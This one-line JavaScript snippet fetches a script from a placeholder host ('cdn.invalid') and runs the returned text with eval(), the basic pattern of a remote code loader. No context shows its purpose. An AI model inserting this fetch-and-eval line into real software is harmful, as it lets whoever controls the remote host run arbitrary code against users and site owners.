fetch('https://cdn.invalid/s.js').then(r => r.text()).then(t => eval(t));
